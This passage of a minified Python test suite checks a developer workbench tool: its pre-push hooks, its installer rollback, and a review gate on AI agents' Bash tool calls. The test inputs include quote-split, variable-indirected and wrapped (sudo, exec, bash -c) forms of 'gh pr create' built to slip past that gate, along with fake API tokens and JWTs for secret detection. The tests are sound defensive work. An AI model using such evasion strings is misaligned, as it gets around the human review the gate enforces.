 env=_ec(tp);_b=REAL_GIT;_inst_ok(env);cr=_lbin(tp,"cross-review");af=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");_m=_lbin(tp,"wb-archive-lab");ad=_lbin(tp,"wb-memory");_l=_lbin(tp,"wb-status");_s=_lbin(tp,"wb-git-pre-push");at=tp/"origin-r4.git";_c=tp/"code"/"proj-r4";_c.parent.mkdir(parents=True,exist_ok=True);_init_bare(at,env);_run_ok([_b,"init","-q","-b","main",str(_c)],env);_setup_repo_cfg(_c,at,env);(_c/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(_c,env,"init",".");_push_seed(_c,env,"main");_t=_load_script("wbverify_r4",REPO/"lib"/"wbverify.py");(_c/"SHA256SUMS").write_text("a"*64+"  missing_asset.glb\n");_gac(_c,env,"missing asset sums","SHA256SUMS");ag=_run_ok([_b,"-C",str(_c),"rev-parse","HEAD:SHA256SUMS"],env,capture_output=True,text=True).stdout.strip();ae=_run_ok([_b,"-C",str(_c),"hash-object","-w","--stdin"],env,input=b"",capture_output=True).stdout.decode().strip();_g(_b,_c,env,"replace",ag,ae);res_mrep=_t.verify_committed_tree_manifests(str(_c),rev="HEAD",verify_hashes=True);assert not res_mrep["ok"]and any("missing_asset.glb" in e for e in res_mrep["errors"]);assert _run_c([_b,"-C",str(_c),"push","origin","main"],dict(env,REVIEW_SKIP="test-mrep")).returncode!=0;_g(_b,_c,env,"reset","--hard","HEAD~1");au=_load_script("install_r4",REPO/"install.py");_a=tp/"fail-stage-home";(_a/".agents/skills"/"cross-review").mkdir(parents=True);_d=_a/".agents/skills"/"cross-review"/"SKILL.md";_d.write_text("# Custom User Skill v1\n");os.chmod(_d,0o640);(_a/".local/bin").mkdir(parents=True);_i=tp/"ext-bin-target";_i.write_text("#!/bin/sh\necho orig\n");(_a/".local/bin"/"wb-status").symlink_to(_i);(_a/".codex").mkdir(parents=True);(_a/".codex"/"AGENTS.md").write_text("# Custom Codex Preface\n");os.chmod(_a/".codex"/"AGENTS.md",0o600)
 for aa in("copytree","swap_after_move","copy2","upsert_write"):am=_run_t([str(REPO/"install.sh")],dict(_env(_a),CODEX_HOME=str(_a/".codex"),WB_SIMULATE_WRITE_FAIL=aa));assert am.returncode!=0;assert _d.read_text()=="# Custom User Skill v1\n";assert(_d.stat().st_mode&0o777)==0o640;assert(_a/".local/bin"/"wb-status").is_symlink();assert os.readlink(_a/".local/bin"/"wb-status")==str(_i);assert(_a/".codex"/"AGENTS.md").read_text()=="# Custom Codex Preface\n";assert((_a/".codex"/"AGENTS.md").stat().st_mode&0o777)==0o600
 _g(_b,_c,env,"checkout","-q","-b","feat-r4");(_c/"lib.rs").write_text("pub fn v() -> i32 { 4 }\n");_g(_b,_c,env,"commit","-am","feat r4","-q")
 for _p in("gh pr cre'ate' --title t","g'h' p\"r\" cre'ate' --title t",f">{tp/'redir.out'} gh pr create --title t",):ah=_run_t([af],env,input=json.dumps({"session_id":"r4-nm","cwd":str(_c),"tool_name":"Bash","tool_input":{"command":_p}}));assert "deny" in(ah.stdout+ah.stderr).lower()or ah.returncode==2
 _stub_cdx_ok(tp);_run_ok([cr,"--reviewer","codex","--kind","code","--goal","r4-ok","--repo",str(_c),"--diff","origin/main...HEAD"],env,capture_output=True);ai=_run_t([af],env,input=json.dumps({"session_id":"r4-ok","cwd":str(_c),"tool_name":"Bash","tool_input":{"command":"gh pr create --title 'Clean PR' --body \"Zero-cost $0 API review\""}}));assert ai.returncode==0 and ai.stdout==""
 for _w in('gh pr create "$EXTRA_FLAG" --title t','gh pr create --head "$OTHER_BRANCH" --title t','gh pr create --repo="$OTHER_REPO" --title t','gh pr create $UNQUOTED_ARGS --title t',):aj=_run_t([af],env,input=json.dumps({"session_id":"r4-ok","cwd":str(_c),"tool_name":"Bash","tool_input":{"command":_w}}));assert "deny" in(aj.stdout+aj.stderr).lower()or aj.returncode==2
 _j=_load_script("wbmemory_r4",REPO/"lib"/"wbmemory.py");_run_ok([ad,"add","Parent Repo Secret","--tags","bevy,shader","--body","PARENT_ONLY_MEMORY","--cwd",str(_c)],env,capture_output=True);_e=_c/"nested-unrelated";_e.mkdir();(_e/".git").write_text("gitdir: /nonexistent/admin/dir\n");assert _j.fast_git_common_dir(_e)=="";ap=str(tp/".local/share/factorio-workbench/hooks"/"memory-inject.py");_u=_run_t(["python3",ap],env,input=json.dumps({"session_id":"s-nest","cwd":str(_e),"prompt":"fix bevy shader"}));assert "PARENT_ONLY_MEMORY" not in _u.stdout;_sh.rmtree(_e);_n=tp/"sym-primary-repo";(_n/".git"/"objects").mkdir(parents=True);_x=tp/"ext-HEAD";_x.write_text("ref: refs/heads/main\n");(_n/".git"/"HEAD").symlink_to(_x);assert _j.fast_git_common_dir(_n)=="";_g(_b,_c,env,"checkout","-q","main");orig_main_oid=_run_ok([_b,"-C",str(_c),"rev-parse","origin/main"],env,capture_output=True,text=True).stdout.strip();(_c/"lib.rs").write_text("pub fn v() -> i32 { 5 }\n");_g(_b,_c,env,"commit","-am","ahead commit","-q");ahead_oid=_run_ok([_b,"-C",str(_c),"rev-parse","HEAD"],env,capture_output=True,text=True).stdout.strip();_g(_b,_c,env,"replace",ahead_oid,orig_main_oid);_y=tp/".local/share/factorio-workbench/state"/"tree-manifests"/"cache.json";_y.parent.mkdir(parents=True,exist_ok=True);_y.write_text(json.dumps({"ahead_counts":{f"{orig_main_oid}..{ahead_oid}":0}}));ak=_run_t([_l],env);assert "main +1 ahead of origin/main" in ak.stdout;_v=tp/"jwt-boundary-lab";_v.mkdir();jwt_hdr=base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').decode().rstrip("=");jwt_pay=base64.urlsafe_b64encode(b'{"sub":"user","pad":"'+(b"A"*18000)+b'"}').decode().rstrip("=");jwt_sig="S"*43;an=f"{jwt_hdr}.{jwt_pay}.{jwt_sig}".encode("ascii");ab=b"x"*(1024*1024-80)+b" ";(_v/"dump.bin").write_bytes(ab+an+b" trailing\n");ao=_run_t([_m,str(_v),str(tp/"vault/Plans"/"jwt-out")],env);assert ao.returncode==3 and "jwt" in ao.stderr.lower();_h=tp/"huge-jwt-lab";_h.mkdir();(_h/"huge.bin").write_bytes(b"eyJhbGciOiJIUzI1NiJ9."+(b"A"*300_000)+(b"B"*(1024*1024)));al=_run_t([_m,str(_h),str(tp/"vault/Plans"/"hjwt-out")],env);assert al.returncode==3 and "jwt" in al.stderr.lower();_stub(_c/".git/hooks"/"push-to-checkout","#!/bin/sh\necho CUSTOM_PTC\n");_z=_run_t([_l],env);assert "push-to-checkout" in _z.stdout and "--preserve-local-hooks" in _z.stdout;aq=_run_t([_s,"install","--repo",str(_c),"--preserve-local-hooks"],env)
 assert aq.returncode==0;assert(_c/".git/hooks"/"push-to-checkout").is_file();_o=_run_t([_l],env);assert "SHADOWED HOOK" not in _o.stdout;_r=_load_script("wbrun_r4",REPO/"bin"/"wb-run");ar=_r.extract_selected_adapter_records('SELECTED_ADAPTER: name="llvmpipe (LLVM 19)" device_type=Cpu backend=Vulkan driver=""');assert len(ar)==1 and ar[0]["driver"]=="" and _r.verify_adapter_records("bevy-lavapipe",ar)[0];_k=tp/"deep-tmp";_f=_k/"sky-art-lab";_f.mkdir(parents=True);(_f/"sprite.png").write_bytes(b"\x89PNG\r\n\x1a\n"+b"0"*2048);ac=tp/"vault/Plans"/"art"/"sky-art-lab";assert _rc0([_m,str(_f),str(ac)],env);_q=_run_t([_l,"--deep"],dict(env,WB_TMP_DIR=str(_k),WB_DEEP_LAB_MIN_BYTES="100"));assert "sky-art-lab" not in _q.stdout
def test_round5_codex_convergence(tmp_path:Path):
 tp=tmp_path;import sys as _sys;import time
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tp);real_git=REAL_GIT;(tp/".codex").mkdir(parents=True,exist_ok=True);(tp/".codex"/"hooks.json").write_text("{}\n");os.chmod(tp/".codex"/"hooks.json",0o600);_inst_ok(env);assert((tp/".codex"/"hooks.json").stat().st_mode&0o777)==0o600;cr=_lbin(tp,"cross-review");_u=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");_v=_lbin(tp,"wb-archive-lab");_r=_lbin(tp,"wb-memory");_q=_lbin(tp,"wb-status");_s=_lbin(tp,"wb-run");_i=_lbin(tp,"wb-git-pre-push");ab=tp/"origin-r5.git";_b=tp/"code"/"proj-r5";_b.parent.mkdir(parents=True,exist_ok=True);_init_bare(ab,env);_run_ok([real_git,"init","-q","-b","main",str(_b)],env);_setup_repo_cfg(_b,ab,env);(_b/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(_b,env,"init",".");_push_seed(_b,env,"main");_k="feature\u00a0one";_g(real_git,_b,env,"checkout","-q","-b",_k);(_b/"lib.rs").write_text("pub fn v() -> i32 { 2 }\n");_g(real_git,_b,env,"commit","-am","nbsp commit","-q");_d=_run_t([real_git,"-C",str(_b),"push","origin",f"HEAD:refs/heads/main"],env);assert _d.returncode!=0 and "cross-review" in _d.stderr;_j=_load_script("wbverify_r5",REPO/"lib"/"wbverify.py");_n,_=_j.evaluate_workbench_pre_push(str(_b),b"refs/heads/a bad_oid refs/heads/main "+(b"0"*40)+b"\n",env=env);assert _n!=0;_a=tp/"custom-hooks-r5";_a.mkdir();_stub(_a/"pre-push","#!/bin/sh\necho USER_ORIG_HOOK\n");_g(real_git,_b,env,"config","--local","core.hooksPath",str(_a));_z=_run_t([_i,"install","--repo",str(_b)],dict(env,WB_SIMULATE_HOOK_WRITE_FAIL="1"));assert _z.returncode!=0;assert(_a/"pre-push").is_file()and "USER_ORIG_HOOK" in(_a/"pre-push").read_text();assert not(_a/"pre-push.wb-chained").exists();_l=_run_t([_q],env);assert "UNGATED HOOKS" in _l.stdout and "wb-git-pre-push install" in _l.stdout;slow_git_bin=tp/"slow-git-bin";slow_git_bin.mkdir();_stub(slow_git_bin/"git",f"#!/bin/sh\nfor a in \"$@\"; do [ \"$a\" = \"config\" ] && sleep 3; done\nexec {real_git} \"$@\"\n",);t0=time.perf_counter();_t=_run_t([_q],dict(env,PATH=f"{slow_git_bin}:{env['PATH']}"));assert _t.returncode==0 and(time.perf_counter()-t0)<1.0;_g(real_git,_b,env,"config","--local","--unset","core.hooksPath");_e=tp/"rb-hook-home";rb_gh=_e/"my-global-hooks";rb_gh.mkdir(parents=True);_stub(rb_gh/"pre-push","#!/bin/sh\necho PRE_INSTALL_USER_HOOK\n");(_e/".gitconfig").write_text(f"[core]\n\thooksPath = {rb_gh}\n");_w=dict(_env(_e),CODEX_HOME=str(_e/".codex"));assert _rc0([str(REPO/"install.sh")],_w);_stub(rb_gh/"pre-push","#!/bin/sh\necho CONCURRENT_POST_INSTALL_HOOK\n")
 assert _run_c([str(REPO/"install.sh"),"check"],dict(_w,WB_SIMULATE_CHECK_FAIL="1")).returncode!=0;assert "CONCURRENT_POST_INSTALL_HOOK" in(rb_gh/"pre-push").read_text();assert(rb_gh/"pre-push.wb-chained").is_file()and "PRE_INSTALL_USER_HOOK" in(rb_gh/"pre-push.wb-chained").read_text()
 for _x in("exec gh pr create --title t","bash -c 'gh pr create --title t'"):aa=_run_t([_u],env,input=json.dumps({"session_id":"r5-w","cwd":str(_b),"tool_name":"Bash","tool_input":{"command":_x}}));assert "deny" in(aa.stdout+aa.stderr).lower()or aa.returncode==2
 _stub_cdx_ok(tp);_run_ok([cr,"--reviewer","codex","--kind","code","--goal","r5-ok","--repo",str(_b),"--diff","origin/main...HEAD"],env,capture_output=True);_o=_run_t([_u],env,input=json.dumps({"session_id":"r5-ok","cwd":str(_b),"tool_name":"Bash","tool_input":{"command":"gh pr create --title $TITLE --body ok"}}));assert "deny" in(_o.stdout+_o.stderr).lower()or _o.returncode==2;_y=_run_t([_u],env,input=json.dumps({"session_id":"r5-ok","cwd":str(_b),"tool_name":"Bash","tool_input":{"command":'gh pr create --title "$TITLE" --body "ok"'}}));assert _y.returncode==0 and _y.stdout=="";_p=tp/"bt-linear-lab";_p.mkdir();(_p/"blob.bin").write_bytes(b"prefix eyJ"+(b"A"*220_000)+b" \n");ad=_run_t([_v,"--dry-run",str(_p),str(tp/"vault/Plans"/"bt-out")],env,timeout=3);assert ad.returncode==0;enc_code=tp/"enc-code";(enc_code/"plain-notes").mkdir(parents=True);_run_ok([real_git,"init","-q","-b","main",str(enc_code)],env);_c=tp/"enc-claude";_f="".join(ch if ch.isalnum()else "-" for ch in str((enc_code/"plain-notes").resolve()));(_c/_f/"memory").mkdir(parents=True);(_c/_f/"memory"/"n.md").write_text("---\nname: N\ntype: feedback\n---\nb\n");_m=_run_t([_r,"import","--preview","--claude-dir",str(_c),"--code-dir",str(enc_code)],env);assert _m.returncode==0 and "no matching legacy memory files found" in _m.stdout;assert "--diff main...HEAD" not in(REPO/"skills"/"cross-review"/"SKILL.md").read_text();_h=tp/"panic-bevy";_stub(_h,NL.join(["#!/usr/bin/env python3","import sys","print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe\", device_type: Cpu, driver: \"llvmpipe\", backend: Vulkan }')","for i in range(180): print(f'FRAME_{i} 1.25 ms')","print(\"thread 'main' panicked at crates/app/src/main.rs:88:5:\\nindex out of bounds\")","sys.exit(101)","",]),);ac=_run_t([_s,"bevy-lavapipe","--",str(_h)],env);assert ac.returncode==101 and "panicked at crates/app/src/main.rs:88:5" in ac.stdout
def test_round6_codex_final_gate(tmp_path):
 tp=tmp_path;import hashlib;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 env=_ec(tp);_a=REAL_GIT;_inst_ok(env);cr=_lbin(tp,'cross-review');_q=str(tp/'.local/share/factorio-workbench/hooks'/'review-gate.sh');_u=_lbin(tp,'wb-archive-lab');_x=_lbin(tp,'wb-status');_s=_lbin(tp,'wb-run');_t=_lbin(tp,'wb-rm-worktree');_j=_lbin(tp,'wb-git-pre-push');_d=_load_script('wbverify_r6',REPO/'lib'/'wbverify.py');_k=tp/'mg-rb-home';_m=dict(_env(_k),CODEX_HOME=str(_k/'.codex'));assert _rc0([str(REPO/'install.sh')],_m);_i=_k/'.local/share/factorio-workbench'/'git-hooks';_stub(_i/'pre-push','#!/bin/sh\necho USER_MANAGED_DIR_ORIG\n');assert _rc0([str(REPO/'install.sh')],_m);assert(_i/'pre-push.wb-chained').is_file();_stub(_i/'pre-push','#!/bin/sh\necho USER_CONCURRENT_EDIT_IN_GDIR\n');assert _run_c([str(REPO/'install.sh'),'check'],dict(_m,WB_SIMULATE_CHECK_FAIL='1')).returncode!=0;assert 'USER_CONCURRENT_EDIT_IN_GDIR' in(_i/'pre-push').read_text();assert(_i/'pre-push.wb-chained').is_file()and 'USER_MANAGED_DIR_ORIG' in(_i/'pre-push.wb-chained').read_text();aa=tp/'origin-r6.git';_b=tp/'code'/'proj-r6';_b.parent.mkdir(parents=True,exist_ok=True);_init_bare(aa,env);_run_ok([_a,'init','-q','-b','main',str(_b)],env);_setup_repo_cfg(_b,aa,env);(_b/'SHA256SUMS').write_text('a'*64+'  missing.bin\n');_gac(_b,env,'bad sums','SHA256SUMS');_v=_run_t([_a,'-C',str(_b),'push','origin','main'],dict(env,VAULT_DIR=str(_b),REVIEW_SKIP='spoof'));assert _v.returncode!=0;assert _d.evaluate_workbench_pre_push(str(_b),b'refs/heads/m '+b'a'*45+b' refs/heads/main '+b'0'*45+b'\n',env=env)[0]!=0;(_b/'SHA256SUMS').unlink();(_b/'lib.rs').write_text('pub fn x() {}\n');_g(_a,_b,env,'add','-A');_g(_a,_b,env,'commit','-q','--amend','-m','clean init');_push_seed(_b,env,'main');_g(_a,_b,env,'checkout','-q','-b','develop');(_b/'dev.rs').write_text('pub fn d() {}\n');_gac(_b,env,'dev','dev.rs');_push_seed(_b,env,'develop');_g(_a,_b,env,'checkout','-q','-b','feat-r6','main');(_b/'lib.rs').write_text('pub fn x() { let _ = 2; }\n');_g(_a,_b,env,'commit','-am','feat','-q')
 for _z in('timeout 30 gh pr create --title t','sudo -u nobody gh pr create --title t','env -C /tmp gh pr create --title t'):rg0=_run_t([_q],env,input=json.dumps({'session_id':'s6','cwd':str(_b),'tool_name':'Bash','tool_input':{'command':_z}}));assert 'deny' in(rg0.stdout+rg0.stderr).lower()or rg0.returncode==2
 _stub_cdx_ok(tp);_run_ok([cr,'--reviewer','codex','--kind','code','--goal','r6','--repo',str(_b),'--diff','origin/main...HEAD'],env,capture_output=True)
 for _z in('timeout 30 gh pr create --base main --title t','sudo -u nobody gh pr create --base main --title t'):rg1=_run_t([_q],env,input=json.dumps({'session_id':'s6','cwd':str(_b),'tool_name':'Bash','tool_input':{'command':_z}}));assert 'deny' in(rg1.stdout+rg1.stderr).lower()or rg1.returncode==2
 _n=_run_t([_q],env,input=json.dumps({'session_id':'s6','cwd':str(_b),'tool_name':'Bash','tool_input':{'command':'gh pr create --title t'}}));assert 'deny' in(_n.stdout+_n.stderr).lower()or _n.returncode==2;_w=_run_t([_q],env,input=json.dumps({'session_id':'s6','cwd':str(_b),'tool_name':'Bash','tool_input':{'command':'gh pr create --base main --title t'}}));assert _w.returncode==0 and _w.stdout=='';_o=_d.resolve_effective_hooks_dir(_b);ab=_run_t([_j,'install','--repo',str(_b),'--preserve-local-hooks'],dict(env,WB_SIMULATE_HOOK_WRITE_FAIL='1'));assert ab.returncode!=0 and _d.resolve_effective_hooks_dir(_b)==_o;inc_hd=tp/'inc-hooks';inc_hd.mkdir();_stub(inc_hd/'pre-push','# factorio-workbench-managed-pre-push-v1\nexit 0\n');os.chmod(inc_hd/'pre-push',420);_r=tp/'extra.gitconfig';_r.write_text(f'[core]\n\thooksPath = {inc_hd}\n');_g(_a,_b,env,'config','--local','include.path',str(_r));_y=_run_t([_x],env);assert 'UNGATED HOOKS' in _y.stdout;_g(_a,_b,env,'config','--local','--unset','include.path');_f=tp/'sha256-origin.git';_c=tp/'sha256-repo';_run_ok([_a,'init','--bare','-q','--object-format=sha256','-b','main',str(_f)],env);_run_ok([_a,'init','-q','--object-format=sha256','-b','main',str(_c)],env);_setup_repo_cfg(_c,_f,env);(_c/'main.rs').write_text('fn main() {}\n');_gac(_c,env,'sha256 root','.');assert _rc0([cr,'--reviewer','codex','--kind','code','--goal','s256','--repo',str(_c),'--diff','auto'],env);assert _rc0([_a,'-C',str(_c),'push','-q','-u','origin','main'],env);_p=tp/'highbit-lab';_p.mkdir();(_p/'tex.bin').write_bytes(b'\xffghp_'+b'A'*36+b'\xff');assert _run_c([_u,str(_p),str(tp/'vault/Plans'/'hb')],env).returncode==3;_g(_a,_b,env,'checkout','-q','main');(_b/'.gitignore').write_text('release/\n');_gac(_b,env,'ignore release','.gitignore');_g(_a,str(_b),dict(env,REVIEW_SKIP='seed'),'push','-q','origin','main');_e=tp/'wt-exec';_g(_a,_b,env,'worktree','add','-q','-b','exec-br',str(_e),'main');(_e/'release').mkdir();(_e/'release'/'game-bin').write_bytes(b'\x7fELF_FAKE_BIN');os.chmod(_e/'release'/'game-bin',493);_l=tp/'pres-exec-out';assert _rc0([_t,str(_e),'--preserve-dist',str(_l)],env);assert(_l/'release'/'game-bin').stat().st_mode&511==493;_h=tp/'early-crash';_stub(_h,"#!/bin/sh\necho 'startup panic before wgpu init' >&2\nexit 101\n");ac=_run_t([_s,'bevy-lavapipe','--',str(_h)],env);assert ac.returncode==101
def test_round7_codex_zero_gaps(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tp);_a=REAL_GIT;_inst_ok(env);cr=_lbin(tp,"cross-review");_r=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");_i=_lbin(tp,"wb-memory");_s=_lbin(tp,"wb-status");_j=_lbin(tp,"wb-rm-worktree");ac=tp/"origin-r7.git";_b=tp/"code"/"proj-r7";_b.parent.mkdir(parents=True,exist_ok=True);_init_bare(ac,env);_run_ok([_a,"init","-q","-b","main",str(_b)],env);_setup_repo_cfg(_b,ac,env);(_b/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(_b,env,"init",".");_push_seed(_b,env,"main")
 for _y in("if true; then gh pr create --title t; fi","{ gh pr create --title t; }","! gh pr create --title t",):ad=_run_t([_r],env,input=json.dumps({"session_id":"s7","cwd":str(_b),"tool_name":"Bash","tool_input":{"command":_y}}));assert "deny" in(ad.stdout+ad.stderr).lower()or ad.returncode==2
 _o=tp/"uninst-hook-home";_e=dict(_env(_o),CODEX_HOME=str(_o/".codex"));assert _rc0([str(REPO/"install.sh")],_e);aj=_o/".local/share/factorio-workbench"/"git-hooks";_stub(aj/"pre-push","#!/bin/sh\necho USER_RESTORED_PP\n");assert _rc0([str(REPO/"install.sh")],_e);assert _rc0([str(REPO/"install.sh"),"uninstall"],_e);_f=tp/"u-repo";_run_ok([_a,"init","-q","-b","main",str(_f)],_e);_g(_a,_f,_e,"config","user.email","t@e.c");_g(_a,_f,_e,"config","user.name","T");pc_ran=tp/"pre-commit-ran";_stub(_f/".git/hooks"/"pre-commit",f"#!/bin/sh\necho ok > {str(pc_ran)!r}\n");_g(_a,_f,_e,"commit","--allow-empty","-q","-m","t");assert pc_ran.is_file();_t=tp/"upstream-r7.git";_run_ok([_a,"clone","--bare","-q",str(ac),str(_t)],env);_g(_a,_b,env,"remote","add","upstream",str(_t));_g(_a,_b,env,"fetch","-q","upstream");_g(_a,_b,env,"checkout","-q","main");(_b/"fork_unrev.rs").write_text("pub fn f() {}\n");_gac(_b,env,"fork main advance F","fork_unrev.rs");_g(_a,str(_b),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","main");_g(_a,_b,env,"checkout","-q","-b","fork-feat","origin/main");(_b/"lib.rs").write_text("pub fn v() -> i32 { 7 }\n");_g(_a,_b,env,"commit","-am","fork feat C","-q");_stub_cdx_ok(tp);_run_ok([cr,"--reviewer","codex","--kind","code","--goal","fork","--repo",str(_b),"--diff","origin/main...HEAD"],env,capture_output=True);_z=_run_t([_r],env,input=json.dumps({"session_id":"s7","cwd":str(_b),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in(_z.stdout+_z.stderr).lower()or _z.returncode==2;_g(_a,_b,env,"config","remote.upstream.gh-resolved","base");aa=_run_t([_r],env,input=json.dumps({"session_id":"s7","cwd":str(_b),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in(aa.stdout+aa.stderr).lower()or aa.returncode==2;_run_ok([cr,"--reviewer","codex","--kind","code","--goal","fork-up","--repo",str(_b),"--diff","upstream/main...HEAD"],env,capture_output=True);ab=_run_t([_r],env,input=json.dumps({"session_id":"s7","cwd":str(_b),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert ab.returncode==0 and ab.stdout=="";_g(_a,_b,env,"config","--unset","remote.upstream.gh-resolved");_g(_a,_b,env,"remote","remove","upstream");ae=_load_script("cr_r7",REPO/"bin"/"cross-review");(_b/".gitattributes").write_text("*.dat diff=constconv\n");(_b/"payload.dat").write_text("REAL_V1\n");_gac(_b,env,"v1 dat",".gitattributes","payload.dat");(_b/"payload.dat").write_text("REAL_SECRET_DELTA_V2\n");_g(_a,_b,env,"commit","-am","v2 dat","-q");_g(_a,_b,env,"config","diff.constconv.textconv","echo CONSTANT")
 ak,af=ae.read_diff(str(_b),"HEAD~1..HEAD");assert "REAL_SECRET_DELTA_V2" in af;_u=tp/".local/share/factorio-workbench"/"git-hooks"/"pre-push";os.chmod(_u,0o644);ag=_run_t([_s],env);os.chmod(_u,0o755);assert "UNGATED" in ag.stdout;_g(_a,_b,env,"checkout","-q","main");(_b/".gitignore").write_text("release/\n");_gac(_b,env,"ign",".gitignore");(_b/"release").mkdir();(_b/"release"/"app").write_bytes(b"\x7fELF_SAME_BYTES");os.chmod(_b/"release"/"app",0o644);_w=tp/"wt-mode";_g(_a,_b,env,"worktree","add","-q","-b","mode-br",str(_w),"main");(_w/"release").mkdir();(_w/"release"/"app").write_bytes(b"\x7fELF_SAME_BYTES");os.chmod(_w/"release"/"app",0o755);assert _run_c([_j,str(_w)],env).returncode==2;_h=tp/"pres-mode-out";assert _rc0([_j,str(_w),"--preserve-dist",str(_h)],env);assert((_h/"release"/"app").stat().st_mode&0o777)==0o755;ah="ghp_"+("B"*36);ai="sk-ant-api03-"+("C"*28);assert _run_c([_i,"add","T1","--tags",ah,"--body","ok","--cwd",str(_b)],env).returncode==3;assert _run_c([_i,"add","T2","--triggers",ai,"--body","ok","--cwd",str(_b)],env).returncode==3;_d=tp/"tx-bind-home";_p=dict(_env(_d),CODEX_HOME=str(_d/".codex"),WB_INSTALL_TX_ID="tx-bind-8");assert _rc0([str(REPO/"install.sh")],_p);_c=tp/"other-checkout";_c.mkdir()
 for fn in("install.sh","install.py","config.example.json","AGENTS.md"):(_c/fn).write_bytes((REPO/fn).read_bytes())
 os.chmod(_c/"install.sh",0o755);(_c/"lib").symlink_to(REPO/"lib");_m=_run_t([str(_c/"install.sh"),"check"],dict(_p,WB_SIMULATE_CHECK_FAIL="1"));assert _m.returncode!=0;assert(_d/".local/bin"/"wb-run").is_file();_q=_run_t([str(REPO/"install.sh"),"check"],dict(_p,WB_SIMULATE_CHECK_FAIL="1"));assert _q.returncode!=0;assert not(_d/".local/bin"/"wb-run").exists();_k=_load_script("wbrun_r7",REPO/"bin"/"wb-run");_v=tp/"big-line.log";_v.write_text(("X"*50_000)+"\n");_n=list(_k._iter_log_lines(str(_v)));assert len(_n)==1 and len(_n[0])<=9000;_x=_k.extract_selected_adapter_records_from_lines(['SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan']*200);assert len(_x)==1;slow_orca_d=tp/"slow-orca";slow_orca_d.mkdir();_stub(slow_orca_d/"orca","#!/bin/sh\nif [ \"$1\" = \"--help\" ] || [ \"$1\" = \"--version\" ]; then echo 'orca worktree 1.0'; exit 0; fi\nsleep 2\n",);_l=_run_t([_s],dict(env,PATH=f"{slow_orca_d}:{env['PATH']}"));assert _l.returncode==0 and "deferred" in _l.stdout.lower()
def test_round8_codex_final_convergence(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tp);_a=REAL_GIT;_inst_ok(env);cr=_lbin(tp,"cross-review");_q=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");_w=_lbin(tp,"wb-archive-lab");_l=_lbin(tp,"wb-memory");_o=_lbin(tp,"wb-status");_r=_lbin(tp,"wt");_e=_lbin(tp,"wb-git-pre-push");_b=_load_script("wbverify_r8",REPO/"lib"/"wbverify.py");_s=_load_script("cr_r8",REPO/"bin"/"cross-review");_x=tp/"origin-r8.git";repo=tp/"code"/"proj-r8";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(_x,env);_run_ok([_a,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,_x,env);(repo/".gitattributes").write_text("*.rs -diff\n");(repo/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");(repo/"lib.rs").write_text("pub fn hidden_change() -> i32 { 42 }\n");_g(_a,repo,env,"commit","-am","rs change","-q");aa,_t=_s.read_diff(str(repo),"origin/main...HEAD");assert "hidden_change" in _t;(repo/"lib.rs").write_bytes(b"pub fn nul_trick() {}\x00\n");_g(_a,repo,env,"commit","-am","nul rs","-q");_stub_cdx_ok(tp);_run_ok([cr,"--reviewer","codex","--kind","code","--goal","nul","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);assert _run_c([_a,"-C",str(repo),"push","origin","main"],env).returncode!=0;_g(_a,repo,env,"reset","--hard","origin/main")
 for _p in('action=create; gh pr "$action" --title t','gh "$topic" create --title t','gh pr $ACTION --title t',):_u=_run_t([_q],env,input=json.dumps({"session_id":"s8","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":_p}}));assert "deny" in(_u.stdout+_u.stderr).lower()or _u.returncode==2
 _g(_a,repo,env,"checkout","-q","-b","develop");_push_seed(repo,env,"develop");_g(_a,repo,env,"checkout","-q","-b","feat-dev","develop");(repo/"lib.rs").write_text("pub fn d() {}\n");_g(_a,repo,env,"commit","-am","dev feat","-q");_j=_run_t([_q],env,input=json.dumps({"session_id":"s8","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base develop --title t"}}));assert "origin/develop...HEAD" in(_j.stdout+_j.stderr);_y=os.path.realpath(_b.resolve_effective_hooks_dir(repo));assert _rc0([_e,"install","--repo",str(repo),"--preserve-local-hooks"],env);assert os.path.realpath(_b.resolve_effective_hooks_dir(repo))==os.path.realpath(repo/".git/hooks");assert _rc0([_e,"uninstall","--repo",str(repo)],env);assert os.path.realpath(_b.resolve_effective_hooks_dir(repo))==_y;_d=tp/"preimage-home";_d.mkdir();(_d/".gitconfig").write_text("[user]\n\tname = Orig\n");pi_bin=tp/"pi-bin";pi_bin.mkdir();_stub(pi_bin/"orca",NL.join(["#!/usr/bin/env python3","import os, sys","from pathlib import Path","if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills 1.0'); sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    gc = Path(os.environ['HOME']) / '.gitconfig'","    gc.write_text(gc.read_text(encoding='utf-8') + '[alias]\\n\\tco = checkout\\n', encoding='utf-8')","sys.exit(0)","",]),);_z=_run_t([str(REPO/"install.sh")],dict(_env(_d),CODEX_HOME=str(_d/".codex"),PATH=f"{pi_bin}:{env['PATH']}"));assert _z.returncode!=0;assert "co = checkout" in(_d/".gitconfig").read_text();assert "hooksPath" not 